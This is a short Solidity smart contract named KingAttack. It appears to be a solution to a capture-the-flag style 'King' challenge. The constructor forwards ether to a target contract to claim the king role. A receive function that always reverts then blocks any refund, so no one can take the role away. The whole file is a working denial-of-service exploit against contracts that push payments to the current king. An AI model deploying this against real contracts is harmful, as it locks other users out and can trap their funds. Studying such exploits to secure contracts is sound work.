// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract KingAttack {
    address public king;

    constructor(address _king) payable {
        king = _king;
        (bool success, ) = payable(king).call{value: msg.value}("");
        require(success, "Attack failed");
    }

    receive() external payable {
        revert("You shall not dethrone me!");
    }
}
